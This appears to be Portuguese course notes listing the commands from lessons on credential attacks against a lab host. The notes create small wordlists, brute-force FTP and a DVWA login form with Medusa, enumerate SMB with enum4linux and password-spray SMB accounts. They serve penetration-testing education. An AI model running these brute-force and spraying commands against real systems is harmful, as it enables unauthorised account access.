# documentacao

#TODOS OS CÓDIGOS UTILIZADOS NAS AULAS:

ping -c 3 192.168.1.1

#confirma se o serviço FTP está funcionando
ftp 192.168.1.1

#Cria um arquivo de lista de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

#Cria arquivo de lista de senhas
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

#Utilizará as listas anteriores para tentar um ataque de força bruta no protocolo FPT (porta 21)
medusa -h 192.168.1.1 -U users.txt -P pass.txt -M ftp -t 6

#Criar um formulário web no IP de testes
192.168.1.1/dvwa/login.php

#Utilizará força bruta para descobrir o login e senha do formulário Web
medusa -h 192.168.1.1 -U users.txt -P pass.txt -M http \ -m PAGE: '/dvwa/login.php' \ -m FORM: 'username=^USER^&password=^PASS^&login=login' -m 'FAIL=Login failed' -t 6

#Ferramenta para enumeração, onde a saida será registrada no arquivo enum4_output.txt
enum4linux -a 192.168.1.1 | tee enum4_output.txt

#Criará uma Wordlist de usuários para utilização de Password Spraying
echo -e "user\nmsfadmin\nservice" > smb_users.txt

#Wordlist com senhas com probabilidade de acesso para Password Spraying
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

#Irá utilizar as 2 wordlists com o módulo para ataques smb, onde simulará 2 usuários, tendo limitação de 50 hosts o resultado
medusa -h 192.168.1.1 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50

#Testa o resultado do comando anterior para ver se terá resposta positiva de acesso
smbclient -L //192.168.1.1 -U msfadmin
